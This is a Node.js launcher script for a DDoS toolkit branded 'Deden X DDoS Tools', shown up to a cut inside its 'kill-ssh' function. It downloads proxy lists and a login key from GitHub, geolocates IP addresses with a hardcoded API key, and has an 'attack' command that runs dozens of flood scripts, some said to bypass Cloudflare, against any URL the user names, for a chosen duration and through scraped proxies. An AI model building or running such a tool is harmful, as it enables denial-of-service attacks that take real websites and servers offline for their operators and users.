#!/usr/bin/env node

const { exec, spawn  } = require('child_process')
const readline = require('readline')
const url = require('url')
const fs = require('fs')
const axios = require('axios')
const path = require('path')
const version = '5.1.7'
let processList = [];

const permen = readline.createInterface({
  input: process.stdin,
  output: process.stdout
})
// [========================================] //
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}
// [========================================] //
async function banner() {
console.clear()
console.log(`
⠀❍=============================================❍
       \x1b[38;5;88m🔥𝘞𝘦𝘭𝘤𝘰𝘮𝘦 𝘵𝘰 Deden 𝘟 𝘋dos 𝘛𝘰𝘭𝘭𝘴🔥
❍=============================================❍
\x1b[31m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⠤⠶⣷⠲⠤⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⠞⢉⠀⠀⠀⠿⠦⠤⢦⣍⠲⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡤⣤⡞⢡⡶⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⢀⣤⠴⠒⣾⠿⢟⠛⠻⣿⡿⣭⠿⠁⢰⠰⠀⠀⠀⠄⣄⣀⡀⠀⠀⠘⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⢰⣿⣿⣦⡀⠙⠛⠋⠀⠀⠉⠻⠿⢷⣦⣿⣤⣤⣤⣤⣀⣈⠉⠛⠽⣆⡒⣿⣯⣷⣄⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⠻⣍⠻⠿⣿⣦⣄⡀⢠⣾⠑⡆⠀⠈⠉⠛⠛⢿⡿⠿⠿⢿⣿⣿⣿⣿⠟⠉⠉⢿⣟⢲⢦⣀⠀⠀\x1b[0m
\x1b[36m⠀⠀⠈⠙⠲⢤⣈⠉⠛⠷⢿⣏⣀⡀⠀⠀⠀⢰⣏⣳⠀⠀⠀⠀⠀⣸⣓⣦⠀⠀⠈⠛⠟⠃⣈⣷⡀\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠈⢿⣙⡓⣶⣤⣤⣀⡀⠀⠀⠀⠈⠛⠁⠀⠀⠀⠀⠀⠹⣿⣯⣤⣶⣶⣶⣿⠘⡿⢸⡿\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠀⠀⠙⠻⣿⡛⠻⢿⣯⣽⣷⣶⣶⣤⣤⣤⣤⣄⣀⣀⢀⣀⢀⣀⣈⣥⡤⠶⠗⠛⠋⠀\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠓⠲⣬⣍⣉⡉⠙⠛⠛⠛⠉⠙⠉⠙⠉⣹⣿⠿⠛⠁⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠻⠗⠒⠒⠚⠋⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
=======================================================\x1b[31m| \x1b[34mUser: \x1b[32mRoot \x1b[31m| \x1b[34mVip: \x1b[32mVip \x1b[31m|\x1b[34mExperid:\x1b[32m No Expired\x1b[31m | \x1b[34mTime Limit: \x1b[32m No Limited 
\x1b[31m| \x1b[36mDEFFA X DDOS Tools 2025-2026 \x1b[31m| \x1b[36mt.me/DEFFA568
❍=============================================❍
           𝙳𝙴𝙳𝙴𝙽 𝚇 𝙳𝙳𝙾𝚂 𝙸𝙽𝙵𝙸𝙽𝙸𝚃𝚈
❍=============================================❍
========================================================================`)}
// [========================================] //
async function scrapeProxy() {
  try {
    const response = await fetch('https://raw.githubusercontent.com/Deden-cloud/ddosdeden/refs/heads/main/ui.txt');
    const data = await response.text();
    fs.writeFileSync('proxy.txt', data, 'utf-8');
  } catch (error) {
    console.error(`Error fetching data: ${error.message}`);
  }
}
// [========================================] //
async function scrapeUserAgent() {
  try {
    const response = await fetch('https://raw.githubusercontent.com/rafael453322/PROXYDT/main/proxy.json.txt');
    const data = await response.text();
    fs.writeFileSync('ua.txt', data, 'utf-8');
  } catch (error) {
    console.error(`Error fetching data: ${error.message}`);
  }
}
// [========================================] //
function clearProxy() {
  if (fs.existsSync('proxy.txt')) {
    fs.unlinkSync('proxy.txt');
  }
}
// [========================================] //
function clearUserAgent() {
  if (fs.existsSync('ua.txt')) {
    fs.unlinkSync('ua.txt');
  }
}
// [========================================] //
async function bootup() {
  try {
    console.log(`|| ▓░░░░░░░░░ || 10%`);
    await exec(`npm i axios tls http2 hpack net cluster crypto ssh2 dgram @whiskeysockets/baileys libphonenumber-js chalk gradient-string pino mineflayer proxy-agent`)
    console.log(`|| ▓▓░░░░░░░░ || 20%`);
    const getLatestVersion = await fetch('https://raw.githubusercontent.com/permenmd/cache/main/version.txt');
    const latestVersion = await getLatestVersion.text()
    console.log(`|| ▓▓▓░░░░░░░ || 30%`);
    if (version === latestVersion.trim()) {
    console.log(`|| ▓▓▓▓▓▓░░░░ || 60%`);
    
    const secretBangetJir = await fetch('https://raw.githubusercontent.com/Deden-cloud/ddosdeden/refs/heads/main/key.txt');
    const password = await secretBangetJir.text();
    await console.log(`Login Key Required`)
    permen.question('[\x1b[1m\x1b[31mThunder Security!\x1b[0m]: \n', async (skibidi) => {
      if (skibidi === password.trim()) {
        console.log(`Successfuly Logged`)
        await scrapeProxy()
        console.log(`|| ▓▓▓▓▓▓▓░░░ || 70%`)
        await scrapeUserAgent()
        console.log(`|| ▓▓▓▓▓▓▓▓▓▓ || 100%`)
        await sleep(700)
        console.clear()
        console.log(` D E D E N X D D O S T O O L S ${version}`)
        await sleep(1000)
		    await banner()
        console.log(`Type "help" For Showing All Available Command`)
        sigma()
      } else {
        console.log(`key lu slaah tolol bego`)
        process.exit(-1);
      }
    }) 
  } else {
      console.log(`This Version Is Outdated. ${version} => ${latestVersion.trim()}`)
      console.log(`Waiting Auto Update...`)
      await exec(`npm uninstall -g prmnmd-tuls`)
      console.log(`Installing update`)
      await exec(`npm i -g prmnmd-tuls`)
      console.log(`Restart Tools Please`)
      process.exit()
    }
  } catch (error) {
    console.log(`Are You Online?`)
  }
}
// [========================================] //
async function killWifi() {
const wifiPath = path.join(__dirname, `/lib/cache/StarsXWiFi`);
const startKillwiFi = spawn('node', [wifiPath]);
console.log(`
WiFi Killer Has Started
Type exit To Stop
`);
permen.question('[\x1b[1m\x1b[31mRyyzOffc Wifi Killer\x1b[0m]: \n', async (yakin) => {
if (yakin === 'exit') {
  startKillwiFi.kill('SIGKILL')
  console.log(`WiFi Killer Has Ended`)
  sigma()
} else {
  console.log(`do you mean 'exit'?`)
  sigma()
}})
}
// [========================================] //
async function trackIP(args) {
  if (args.length < 1) {
    console.log(`Example: track-ip <ip address>
track-ip 1.1.1.1`);
    sigma();
	return
  }
const [target] = args
  if (target === '0.0.0.0') {
  console.log(`Jangan Di Ulangi Manis Nanti Di Delete User Mu`)
	sigma()
  } else {
    try {
const apiKey = '8fd0a436e74f44a7a3f94edcdd71c696';
const response = await fetch(`https://api.ipgeolocation.io/ipgeo?apiKey=${apiKey}&ip=${target}`);
const res = await fetch(`https://ipwho.is/${target}`);
const additionalInfo = await res.json();
const ipInfo = await response.json();

    console.clear()
    console.log(`
    
\x1b[38;5;88m⠀⠀⠀⣠⠂⢀⣠⡴⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⢤⣄⠀⠐⣄⠀⠀⠀
\x1b[38;5;88m⠀⢀⣾⠃⢰⣿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣿⡆⠸⣧⠀⠀
\x1b[38;5;88m⢀⣾⡇⠀⠘⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⠁⠀⢹⣧⠀
\x1b[38;5;88m⢸⣿⠀⠀⠀⢹⣷⣀⣤⣤⣀⣀⣠⣶⠂⠰⣦⡄⢀⣤⣤⣀⣀⣾⠇⠀⠀⠈⣿⡆
\x1b[38;5;88m⣿⣿⠀⠀⠀⠀⠛⠛⢛⣛⣛⣿⣿⣿⣶⣾⣿⣿⣿⣛⣛⠛⠛⠛⠀⠀⠀⠀⣿⣷
\x1b[38;5;88m⣿⣿⣀⣀⠀⠀⢀⣴⣿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡀⠀⠀⣀⣠⣿⣿
\x1b[38;5;88m⠛⠻⠿⠿⣿⣿⠟⣫⣶⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⣙⠿⣿⣿⠿⠿⠛⠋
\x1b[38;5;88m⠀⠀⠀⠀⠀⣠⣾⠟⣯⣾⠟⣻⣿⣿⣿⣿⣿⣿⡟⠻⣿⣝⠿⣷⣌⠀⠀⠀⠀⠀
\x1b[38;5;88m⠀⠀⢀⣤⡾⠛⠁⢸⣿⠇⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⢹⣿⠀⠈⠻⣷⣄⡀⠀⠀
\x1b[38;5;88m⢸⣿⡿⠋⠀⠀⠀⢸⣿⠀⠀⢿⣿⣿⣿⣿⣿⣿⡟⠀⢸⣿⠆⠀⠀⠈⠻⣿⣿⡇
\x1b[38;5;88m⢸⣿⡇⠀⠀⠀⠀⢸⣿⡀⠀⠘⣿⣿⣿⣿⣿⡿⠁⠀⢸⣿⠀⠀⠀⠀⠀⢸⣿⡇
\x1b[38;5;88m⢸⣿⡇⠀⠀⠀⠀⢸⣿⡇⠀⠀⠈⢿⣿⣿⡿⠁⠀⠀⢸⣿⠀⠀⠀⠀⠀⣼⣿⠃
\x1b[38;5;88m⠈⣿⣷⠀⠀⠀⠀⢸⣿⡇⠀⠀⠀⠈⢻⠟⠁⠀⠀⠀⣼⣿⡇⠀⠀⠀⠀⣿⣿⠀
\x1b[38;5;88m⠀⢿⣿⡄⠀⠀⠀⢸⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⢰⣿⡟⠀
\x1b[38;5;88m⠀⠈⣿⣷⠀⠀⠀⢸⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⠃⠀⠀⢀⣿⡿⠁⠀
\x1b[38;5;88m⠀⠀⠈⠻⣧⡀⠀⠀⢻⣿⣇⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⡟⠀⠀⢀⣾⠟⠁⠀⠀
\x1b[38;5;88m⠀⠀⠀⠀⠀⠁⠀⠀⠈⢿⣿⡆⠀⠀⠀⠀⠀⠀⣸⣿⡟⠀⠀⠀⠉⠀⠀⠀⠀⠀
\x1b[38;5;88m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢿⡄⠀⠀⠀⠀⣰⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
\x1b[38;5;88m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠆⠀⠀⠐⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀
                      Tracking IP Address Result 
========================================================================
 - Flags: ${ipInfo.country_flag}
 - Country: ${ipInfo.country_name}
 - Capital: ${ipInfo.country_capital}
 - City: ${ipInfo.city}
 - ISP: ${ipInfo.isp}
 - Organization: ${ipInfo.organization}
 - lat: ${ipInfo.latitude}
 - long: ${ipInfo.longitude}
      
 Google Maps: https://www.google.com/maps/place/${additionalInfo.latitude}+${additionalInfo.longitude}
`)
    sigma()
  } catch (error) {
      console.log(`Error Tracking ${target}`)
      sigma()
    }
    }
};
// [========================================] //
async function pushOngoing(target, methods, duration) {
  const startTime = Date.now();
  processList.push({ target, methods, startTime, duration })
  setTimeout(() => {
    const index = processList.findIndex((p) => p.methods === methods);
    if (index !== -1) {
      processList.splice(index, 1);
    }
  }, duration * 1000);
}
// [========================================] //
function ongoingAttack() {
  console.log("\nOngoing Attack:\n");
  processList.forEach((process) => {
console.log(`Target: ${process.target}
Methods: ${process.methods}
Duration: ${process.duration} Seconds
Since: ${Math.floor((Date.now() - process.startTime) / 1000)} seconds ago\n`);
  });
}
// [========================================] //
async function handleAttackCommand(args) {
  if (args.length < 3) {
    console.log(`Example: attack <target> <duration> <methods>
attack https://google.com 120 flood`);
    sigma();
	return
  }
const [target, duration, methods] = args
try {
const parsing = new url.URL(target)
const hostname = parsing.hostname
const scrape = await axios.get(`http://ip-api.com/json/${hostname}?fields=isp,query,as`)
const result = scrape.data;

console.clear()
console.log(`

\x1b[31m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣠⠤⠶⣷⠲⠤⣄⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⠞⢉⠀⠀⠀⠿⠦⠤⢦⣍⠲⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⡤⣤⡞⢡⡶⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⢀⣤⠴⠒⣾⠿⢟⠛⠻⣿⡿⣭⠿⠁⢰⠰⠀⠀⠀⠄⣄⣀⡀⠀⠀⠘⣇⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⢰⣿⣿⣦⡀⠙⠛⠋⠀⠀⠉⠻⠿⢷⣦⣿⣤⣤⣤⣤⣀⣈⠉⠛⠽⣆⡒⣿⣯⣷⣄⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[31m⠀⠻⣍⠻⠿⣿⣦⣄⡀⢠⣾⠑⡆⠀⠈⠉⠛⠛⢿⡿⠿⠿⢿⣿⣿⣿⣿⠟⠉⠉⢿⣟⢲⢦⣀⠀⠀\x1b[0m
\x1b[36m⠀⠀⠈⠙⠲⢤⣈⠉⠛⠷⢿⣏⣀⡀⠀⠀⠀⢰⣏⣳⠀⠀⠀⠀⠀⣸⣓⣦⠀⠀⠈⠛⠟⠃⣈⣷⡀\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠈⢿⣙⡓⣶⣤⣤⣀⡀⠀⠀⠀⠈⠛⠁⠀⠀⠀⠀⠀⠹⣿⣯⣤⣶⣶⣶⣿⠘⡿⢸⡿\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠀⠀⠙⠻⣿⡛⠻⢿⣯⣽⣷⣶⣶⣤⣤⣤⣤⣄⣀⣀⢀⣀⢀⣀⣈⣥⡤⠶⠗⠛⠋⠀\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠓⠲⣬⣍⣉⡉⠙⠛⠛⠛⠉⠙⠉⠙⠉⣹⣿⠿⠛⠁⠀⠀⠀⠀⠀⠀\x1b[0m
\x1b[36m⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠉⠉⠻⠗⠒⠒⠚⠋⠉⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\x1b[0m
⠀⠀⠀⠀⠀
                      Attack Has Been Launched
========================================================================
Target   : ${target}
Duration : ${duration}
Methods  : ${methods}
ISP      : ${result.isp}
Ip       : ${result.query}
AS       : ${result.as}
`)
} catch (error) {
  console.log(`Oops Something Went wrong`)
}
const metode = path.join(__dirname, `/lib/cache/${methods}`);
  if (methods === 'flood') {
   pushOngoing(target, methods, duration)
   exec(`node ${metode} ${target} ${duration}`)
	sigma()
  } else if (methods === 'tls') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 100 10`)
    sigma()
      } else if (methods === 'behind-cloudflare') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
      } else if (methods === 'overload') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'random') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'pluto') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'nuke') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
                } else if (methods === 'cloudflare') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
                } else if (methods === 'cipca') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
              } else if (methods === 'attackpanelcombo') {
       pushOngoing(target, methods, duration)
const attackpanel = path.join(__dirname, `/lib/cache/attackpanel`);
const attackpanel2 = path.join(__dirname, `/lib/cache/attackpanel2`);
const ninja = path.join(__dirname, `/lib/cache/ninja`);
        exec(`node ${attackpanel} ${target} ${duration} 300 30 proxy.txt`)
        exec(`node ${attackpanel2} ${target} ${duration} 300 30 proxy.txt`)
        exec(`node ${ninja} ${duration} 30 proxy.txt 300 ${target}`)
          sigma()
            } else if (methods === 'bomba') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'boti') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
      } else if (methods === 'vip') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration}`)
    sigma()
            } else if (methods === 'god') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
                } else if (methods === 'blast') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
                } else if (methods === 'browser') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma() 
    } else if (methods === 'strike') {
      pushOngoing(target, methods, duration)
       exec(`node ${metode} GET ${target} ${duration} 10 90 proxy.txt --full`)
      sigma()
              } else if (methods === 'ciko') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'imut') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'hyper') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'flaying-raw') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'glory') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'deffa') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'floodapi') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
        } else if (methods === 'icmpflood') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'brow') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'cookie') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'speed') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'rawi') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'killpingmew') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'kikaz') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'java') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'floodv2') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
        } else if (methods === 'mixmax') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
      } else if (methods === 'kill') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
        sigma()
          } else if (methods === 'ninja') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
      } else if (methods === 'ddoswebbydeffa') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
        } else if (methods === 'bypass') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
          } else if (methods === 'raw') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration}`)
          sigma()
                  } else if (methods === 'flood1') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
          } else if (methods === 'thunder') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
            } else if (methods === 'netsecure') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
          } else if (methods === 'xp-hold') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
          } else if (methods === 'xp-net') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
                  } else if (methods === 'cibi') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
                  } else if (methods === 'cfgood') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 100 100 proxy.txt`)
    sigma()
                  } else if (methods === 'clasic') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
                      } else if (methods === 'bypassbydeffa') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'ddos11') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'guardresponder') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
          } else if (methods === 'xp-cf') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
          } else if (methods === 'attackpanel') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
          } else if (methods === 'rape') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${duration} 10 proxy.txt 70 ${target}`)
          sigma()
                  } else if (methods === 'cyn') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
            } else if (methods === 'ddosbydeffa') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 100 10`)
    sigma()
          } else if (methods === 'storm') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
          } else if (methods === 'z-sky') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
            } else if (methods === 'nightddos') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 100 10`)
    sigma()
      } else if (methods === 'h2-hold') {
    pushOngoing(target, methods, duration)
     exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
    sigma()
          } else if (methods === 'sky') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
          } else if (methods === 'https') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
          } else if (methods === 'destroy') {
       pushOngoing(target, methods, duration)
        exec(`node ${metode} ${target} ${duration} 300 30 proxy.txt`)
          sigma()
                    } else if (methods === 'combo') {
       pushOngoing(target, methods, duration)
const bypass = path.join(__dirname, `/lib/cache/bypass`);
const cloudflare = path.join(__dirname, `/lib/cache/cloudflare`);
const bypass1 = path.join(__dirname, `/lib/cache/bypass1`);
const bypass2 = path.join(__dirname, `/lib/cache/bypass2`);
        exec(`node ${bypass} ${target} ${duration} 300 30 proxy.txt`)
        exec(`node ${cloudflare} ${target} ${duration} 300 30 proxy.txt`)
        exec(`node ${bypass1} ${target} ${duration} 300 30 proxy.txt`)
        exec(`node ${bypass2} ${duration} 30 proxy.txt 300 ${target}`)
          sigma()
          } else if (methods === 'slim') {
       pushOngoing(target, methods, duration)
const destroy = path.join(__dirname, `/lib/cache/destroy`);
const storm = path.join(__dirname, `/lib/cache/storm`);
const rape = path.join(__dirname, `/lib/cache/rape`);
        exec(`node ${destroy} ${target} ${duration} 100 1 proxy.txt`)
        exec(`node ${storm} ${target} ${duration} 100 1 proxy.txt`)
        exec(`node ${rape} ${duration} 1 proxy.txt 70 ${target}`)
          sigma()
          } else {
    console.log(`Method ${methods} not recognized.`);
  }
};
// [========================================] //
async function killSSH(args) {
  if (args.length < 2) {
    console.log(`Example: kill-ssh <target> <duration>
kill-ssh 123.456.789.10 120 flood`);
    sigma();
	return
  }
const [target, duration] = args
try {
const scrape = await axios.get(`http://ip-api.com/json/${target}?fields=isp,query,as`)
const result = scrape.data;

console.clear()
console.log(`

\x1b[38;5;88m⠀⠀⠀⣠⠂⢀⣠⡴⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⢤⣄⠀⠐⣄⠀⠀⠀
\x1b[38;5;88m⠀⢀⣾⠃⢰⣿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣿⡆⠸⣧⠀⠀
\x1b[38;5;88m⢀⣾⡇⠀⠘⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⠁⠀⢹⣧⠀
\x1b[38;5;88m⢸⣿⠀⠀⠀⢹⣷⣀⣤⣤⣀⣀⣠⣶⠂⠰⣦⡄⢀⣤⣤⣀⣀⣾⠇⠀⠀⠈⣿⡆
\x1b[38;5;88m⣿⣿⠀⠀⠀⠀⠛⠛⢛⣛⣛⣿⣿⣿⣶⣾⣿⣿⣿⣛⣛⠛⠛⠛⠀⠀⠀⠀⣿⣷
\x1b[38;5;88m⣿⣿⣀⣀⠀⠀⢀⣴⣿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡀⠀⠀⣀⣠⣿⣿
\x1b[38;5;88m⠛⠻⠿⠿⣿⣿⠟⣫⣶⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⣙⠿⣿⣿⠿⠿⠛⠋
\x1b[38;5;88m⠀⠀⠀⠀⠀⣠⣾⠟⣯⣾⠟⣻⣿⣿⣿⣿⣿⣿⡟⠻⣿⣝⠿⣷⣌⠀⠀⠀⠀⠀
\x1b[38;5;88m⠀⠀⢀⣤⡾⠛⠁⢸⣿⠇⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⢹⣿⠀⠈⠻⣷⣄⡀⠀⠀
\x1b[38;5;88m⢸⣿⡿⠋⠀⠀⠀⢸⣿⠀⠀⢿⣿⣿⣿⣿⣿⣿⡟⠀⢸⣿⠆⠀⠀⠈⠻⣿⣿⡇
\x1b[38;5;88m⢸⣿⡇⠀⠀⠀⠀⢸⣿⡀⠀⠘⣿⣿⣿⣿⣿⡿⠁⠀⢸⣿⠀⠀⠀⠀⠀⢸⣿⡇
\x1b[38;5;88m⢸⣿⡇⠀⠀⠀⠀⢸⣿⡇⠀⠀⠈⢿⣿⣿⡿⠁⠀⠀⢸⣿⠀⠀⠀⠀⠀⣼⣿⠃
\x1b[38;5;88m⠈⣿⣷⠀⠀⠀⠀⢸⣿⡇⠀⠀⠀⠈⢻⠟⠁⠀⠀⠀⣼⣿⡇⠀⠀⠀⠀⣿⣿⠀
\x1b[38;5;88m⠀⢿⣿⡄⠀⠀⠀⢸⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⢰⣿⡟⠀
